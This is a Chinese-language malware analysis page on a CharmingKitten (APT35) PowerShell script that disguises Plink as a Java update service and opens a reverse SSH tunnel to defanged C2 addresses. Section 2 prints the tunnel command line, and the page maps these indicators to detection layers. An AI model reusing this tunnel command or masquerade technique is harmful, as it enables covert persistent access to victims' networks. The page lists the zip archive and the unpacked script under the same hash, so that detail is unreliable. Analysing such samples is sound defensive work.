---
title: "APT 2026-08 伊朗 CharmingKitten（APT35）iis.ps1（伪装 Java Update Services 的 Plink 443 反向 SSH 隧道与并发 Runspace 实样）"
type: sample-analysis
track: "APT攻击"
platform: "Windows"
family: "CharmingKitten-APT35-Tunnel"
sha256: "2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d"
first_seen: "2026-08-10"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\2447a57cee38107f\2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.ps1"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.zip"
parent_page: "[APT] OilRig（APT34）LinkedIn假招聘恶意宏文档与反沙箱DNS隧道后门.md"
attack_surface: ["Windows-PowerShell-Reverse-SSH-Tunnel", "Windows-Disguised-Plink-Persistence"]
coercion_mechanisms: ["fake-java-update-service-binary-masquerade"]
evasion_techniques: ["port-443-ssh-tunnel-blending", "dual-c2-failover-watchdog", "powershell-async-runspace-concurrency", "echo-y-auto-hostkey-accept"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
---

# APT 2026-08 伊朗 CharmingKitten（APT35）iis.ps1（伪装 Java Update Services 的 Plink 443 反向 SSH 隧道与并发 Runspace 实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d` |
| **归档 SHA-256（MalwareBazaar）** | `2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d` |
| **原始文件名 / 类型** | `iis.ps1` / `ps1`（`21,076` B） |
| **所属赛道 / 平台 / 家族** | `APT攻击` / `Windows` / `CharmingKitten-APT35-Tunnel` |
| **首次捕获日期 / 情报标签** | `2026-08-10` / `104-236-230-184, charmingKitten, greenspile-com, opendir, ps1, WsgiDAV` |
| **本地解包实样路径** | [2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.ps1](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/2447a57cee38107f/2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.ps1) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\2447a57cee38107f\2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.ps1`) |
| **本地原始加密归档路径** | [2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\2447a57cee38107f77c46a531095b4fffc5f2af604e945396172b4f3edb9188d.zip`) |
| **挂载父页面** | [[[APT] OilRig（APT34）LinkedIn假招聘恶意宏文档与反沙箱DNS隧道后门]] |

## 2. 实样深度逆向摘要

2026-08-10 实时捕获的伊朗国家级威胁组织 **`CharmingKitten / APT35`** 21 KB 隧道持久化脚本 `iis.ps1`。脚本将合法 Plink SSH 工具伪装存放在 **`C:\ProgramData\Microsoft\Diagnostic\Java Update Services.exe`**，通过 **`echo Y | $Path <C2> -P 443 -C -R 127[.]0[.]0[.]1:9090:127[.]0[.]0[.]1:49450 -l server -pw <redacted>`** 自动确认主机指纹并在 443 端口建立压缩反向 SSH 隧道（双 C2 容灾 `104[.]236[.]230[.]184` 与 `91[.]224[.]104[.]112`），同时借异步 PowerShell `Runspace`（`WRunner` / `PRunner`）每 60 秒保活守护。

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`ps1` / `21,076` 字节
- **提取网络指标（已去活）**：`hxxp://127[.]0[.]0[.]1:49450/`
- 合法 SSH 客户端伪装 + 443 反向隧道铁证：`C:\ProgramData\Microsoft\Diagnostic\Java Update Services.exe` 实为改名 Plink，利用 `-P 443 -C -R 127.0.0.1:9090:127.0.0.1:49450` 穿透企业仅放行 HTTPS 的出口防火墙。
- 双 C2 + 并发 Runspace 保活：每 60 秒轮询检测连接并主备切换 `104[.]236[.]230[.]184` / `91[.]224[.]104[.]112`。

## 4. 真实诱导与攻击链还原

凭据钓鱼或边缘漏洞突破内网后部署 `iis.ps1` -> 释放改名 Plink 至 `Microsoft\Diagnostic\` 目录 -> 自动接受指纹建立 443 端口反向 SSH 隧道 -> 持久暴露内网代理端口 `49450` 供攻击者横向移动。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 静态命中 `echo Y | ... -P 443 -C -R` + `ProgramData\Microsoft\Diagnostic\` 伪系统名路径；`HSDR` 拦截伪装为 Java 更新程序却携带 Plink 反向转发命令行参数的异常进程。
